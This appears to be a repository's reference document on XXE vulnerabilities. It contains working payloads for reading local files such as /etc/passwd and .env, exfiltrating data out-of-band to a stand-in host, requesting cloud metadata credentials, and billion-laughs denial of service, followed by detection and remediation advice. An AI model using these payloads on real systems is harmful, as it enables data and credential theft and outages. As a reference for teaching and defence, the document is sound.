# Xxe Reports Reports

## File: README.md

```
# XXE Vulnerabilities Repository

This repository contains structured documentation for XML External Entity vulnerabilities.

```

## File: docs/xxe.md

```
# XML External Entity (XXE) Deep Dive  
Comprehensive reference documentation covering XXE exploitation techniques, detection strategies, and complete remediation workflows.

---

# Overview
XML External Entity (XXE) vulnerabilities arise when XML parsers process untrusted XML containing `<!DOCTYPE>` and `<!ENTITY>` declarations.  
If external entities or DTDs are enabled, attackers can abuse:

- **SYSTEM/PUBLIC entity resolution**
- **Local file access** via `file://`
- **Server-Side Request Forgery (SSRF)** via HTTP(S)
- **Out-of-Band data exfiltration (DNS/HTTP)**
- **Recursive entity expansion (DoS)**

XXE results in **information disclosure, SSRF, credential theft, and denial of service**.

---

# Classic XXE (In-Band Disclosure)

## Purpose
Extract sensitive files or data directly returned inside the XML response by the vulnerable application.

## Attack Flow
1. Identify an XML input endpoint (SOAP, XML API, upload field, etc.).  
2. Submit XML containing a malicious `<!DOCTYPE>` defining an external entity pointing to a local file.  
3. If the parser expands the entity and the response reflects it, sensitive contents are disclosed.

## Example Payload
```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>
```

**Explanation:**  
If `&xxe;` is expanded, `/etc/passwd` file contents appear inside `<data>`.

## Root Cause
- Parser uses default insecure configuration (DTD + external entity resolution enabled).
- Application reflects parsed XML data.

## Detection
- Request body containing `<!DOCTYPE` or `<!ENTITY`.
- Responses containing system file formats (e.g., `/etc/passwd`).
- Logs mentioning DTD loading, entity expansion, parser warnings.

---

# Blind XXE (OOB Exfiltration)

## Purpose
Exfiltrate data when responses do not reflect parsed XML content.  
Attacker relies on **HTTP/DNS callbacks** triggered by the server during entity resolution.

## Attack Flow
1. Verify that the parser resolves external SYSTEM entities silently.  
2. Host an OOB receiver (HTTP/DNS).  
3. Submit XXE payload forcing the server to fetch a remote resource containing encoded data.  
4. Observe the callback from the server and extract leaked content.

---

## OOB Exfiltration via HTTP
```xml
<?xml version="1.0"?>
<!DOCTYPE r [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % call SYSTEM "http://oob.example.com/?p=%file;">
  %call;
]>
<r/>
```

## OOB Exfiltration via DNS
```xml
<!DOCTYPE data [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://%file;.oob.example.com/dtd">
  %dtd;
]>
```

---

# SSRF via XXE

## Purpose
Force the XML parser to fetch internal services such as admin panels, internal APIs, or cloud metadata endpoints.

## Example Payload
```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&ssrf;</root>
```

---

# File Read via XXE

## Purpose
Read sensitive local files accessible to the application user account.

## Example Payload
```xml
<!DOCTYPE foo [
  <!ENTITY secret SYSTEM "file:///var/www/html/.env">
]>
<foo>&secret;</foo>
```

---

# DoS — Billion Laughs

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY a "ha">
  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;">
  <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;">
  <!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;">
]>
<root>&d;</root>
```

---

# Operational Remediation Checklist (Combined)

## Immediate Actions
- Block/monitor outbound egress.
- Add WAF rules for `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`.
- Disable DTD/external entity resolution.
- Rotate any exposed credentials.

## Short-Term Actions
- Update XML parsers to secure configurations.
- Audit logs for OOB callbacks and metadata access.
- Validate whether sensitive data was leaked.

## Medium-Term Actions
- Add SIEM rules and dashboards.
- Apply least privilege on filesystem and metadata access.
- Restrict outbound traffic using firewall or security groups.

## Long-Term Actions
- Replace XML interfaces with JSON/REST.
- Add secure code reviews and SAST/SCA checks.
- Build an incident response playbook for XXE/OOB exploitation.

---

# End of Document

```

